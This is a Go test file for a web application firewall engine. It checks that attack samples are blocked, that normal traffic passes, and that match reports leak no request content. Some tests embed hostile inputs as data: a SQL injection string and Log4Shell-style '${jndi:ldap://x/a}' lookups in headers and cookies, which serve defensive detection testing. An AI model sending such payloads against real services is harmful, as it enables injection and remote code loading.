package waf

import (
	"encoding/json"
	"net/http"
	"os"
	"slices"
	"strings"
	"sync"
	"testing"
)

const maxBody = 128 * 1024

type sample struct {
	Name, Attack, Method, URI, Body string
	Headers                         map[string]string
	JSON                            json.RawMessage
}

func (s sample) request() Request {
	header := http.Header{
		"User-Agent": {"Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0"},
		"Accept":     {"*/*"},
	}
	body := []byte(s.Body)
	if s.JSON != nil {
		body = s.JSON
	}
	if len(body) > 0 {
		header.Set("Content-Type", "application/json")
	}
	for name, value := range s.Headers {
		header.Set(name, value)
	}
	return Request{Method: s.Method, URI: s.URI, Host: "app.vilnacrm.com", Header: header, Body: body}
}

func samples(t *testing.T) (normal, attacks []sample) {
	t.Helper()
	text, err := os.ReadFile("testdata/requests.json")
	if err != nil {
		t.Fatal(err)
	}
	var all struct{ Normal, Attacks []sample }
	if err := json.Unmarshal(text, &all); err != nil {
		t.Fatal(err)
	}
	if len(all.Normal) == 0 || len(all.Attacks) == 0 {
		t.Fatal("no samples")
	}
	return all.Normal, all.Attacks
}

func engine(t *testing.T, exclusions bool) *Engine {
	t.Helper()
	e, err := build(maxBody, exclusions)
	if err != nil {
		t.Fatal(err)
	}
	return e
}

func inspect(t *testing.T, e *Engine, r Request) (bool, []Match) {
	t.Helper()
	refused, found, err := e.Inspect(r)
	if err != nil {
		t.Fatal(err)
	}
	return refused, found
}

func TestNormalRequestsPass(t *testing.T) {
	normal, _ := samples(t)
	e := engine(t, true)
	for _, s := range normal {
		if refused, found := inspect(t, e, s.request()); refused || len(found) > 0 {
			t.Errorf("%s: refused=%v, rules %+v", s.Name, refused, found)
		}
	}
}

func TestAttacksAreFound(t *testing.T) {
	_, attacks := samples(t)
	e := engine(t, true)
	for _, s := range attacks {
		refused, found := inspect(t, e, s.request())
		named := slices.ContainsFunc(found, func(m Match) bool { return m.Attack == s.Attack })
		if !refused || !named {
			t.Errorf("%s: refused=%v, want a rule of %s, got %+v", s.Name, refused, s.Attack, found)
		}
	}
}

// Every excluded rule, and the exclusion of passwords, must stop a sample when it is gone.
func TestExclusionsAreNeeded(t *testing.T) {
	normal, _ := samples(t)
	e := engine(t, false)
	seen := map[int]bool{}
	password := false
	for _, s := range normal {
		_, found := inspect(t, e, s.request())
		for _, m := range found {
			seen[m.Rule] = true
			password = password || slices.Contains(m.Parts, "ARGS") || slices.Contains(m.Parts, "ARGS:variables")
		}
	}
	for _, rule := range []int{932125, 932130, 932235, 932260, 942190, 942290} {
		if !seen[rule] {
			t.Errorf("no sample needs the exclusion of rule %d", rule)
		}
	}
	if !password {
		t.Error("no sample needs the exclusion of passwords")
	}
}

func TestMatchHoldsNothingOfTheRequest(t *testing.T) {
	e := engine(t, true)
	const secret = "s3cr3t"
	attack := "1' OR '1'='1 " + secret
	form := sample{Method: "POST", URI: "/" + secret + "?" + secret + "=1%27%20OR%20%271%27%3D%271",
		Body:    `{"email":"` + attack + `"}`,
		Headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded", "X-" + secret: "${jndi:ldap://x/a}", "Cookie": secret + "=${jndi:ldap://x/a}"}}
	body := sample{Method: "POST", URI: "/api/graphql",
		JSON: json.RawMessage(`{"query":"{ a(b: \"` + attack + `\") }","variables":{"` + secret + `":"` + attack + `"},"` + secret + `":"` + attack + `"}`)}
	for _, s := range []sample{form, body} {
		refused, found := inspect(t, e, s.request())
		text, err := json.Marshal(found)
		if err != nil {
			t.Fatal(err)
		}
		if !refused || strings.Contains(strings.ToLower(string(text)), secret) || strings.Contains(string(text), "OR") {
			t.Errorf("refused=%v, %s", refused, text)
		}
	}
	_, found := inspect(t, e, body.request())
	for _, part := range []string{"ARGS:query", "ARGS:variables", "ARGS"} {
		if !slices.ContainsFunc(found, func(m Match) bool { return slices.Contains(m.Parts, part) }) {
			t.Errorf("no match names %s: %+v", part, found)
		}
	}
}

func TestHeadersOfTheEdgeAreNotInspected(t *testing.T) {
	e := engine(t, true)
	r := sample{Method: "GET", URI: "/"}.request()
	for _, name := range ourHeaders {
		r.Header.Set(name, "${jndi:ldap://x/a}")
	}
	if refused, found := inspect(t, e, r); refused {
		t.Errorf("refused: %+v", found)
	}
}

func TestLimits(t *testing.T) {
	e := engine(t, true)
	full := sample{Method: "POST", URI: "/x", Body: strings.Repeat("a", maxBody),
		Headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded"}}
	if refused, found := inspect(t, e, full.request()); refused {
		t.Errorf("a body at the limit is refused: %+v", found)
	}
	many := sample{Method: "POST", URI: "/api/graphql", JSON: json.RawMessage("[" + strings.Repeat("1,", 2000) + "1]")}
	if refused, found := inspect(t, e, many.request()); !refused || found[0].Rule != 10004 {
		t.Errorf("too many arguments: refused=%v %+v", refused, found)
	}
	deep := sample{Method: "POST", URI: "/api/graphql", JSON: json.RawMessage(strings.Repeat("[", 200) + strings.Repeat("]", 200))}
	if refused, _ := inspect(t, e, deep.request()); !refused {
		t.Error("a deep body passes")
	}
}

func TestEngineIsSafeForConcurrentUse(t *testing.T) {
	normal, attacks := samples(t)
	e := engine(t, true)
	var group sync.WaitGroup
	for range 4 {
		group.Go(func() {
			for i := range min(len(normal), len(attacks)) {
				good, _, _ := e.Inspect(normal[i].request())
				bad, _, _ := e.Inspect(attacks[i].request())
				if good || !bad {
					t.Errorf("%s: %v, %s: %v", normal[i].Name, good, attacks[i].Name, bad)
				}
			}
		})
	}
	group.Wait()
}

func BenchmarkInspect(b *testing.B) {
	e, err := New(maxBody)
	if err != nil {
		b.Fatal(err)
	}
	r := sample{Method: "POST", URI: "/api/graphql", JSON: json.RawMessage(`{"query":"query($id: ID!){user(id:$id){id email}}","variables":{"id":"1"}}`)}.request()
	b.ReportAllocs()
	for b.Loop() {
		if _, _, err := e.Inspect(r); err != nil {
			b.Fatal(err)
		}
	}
}
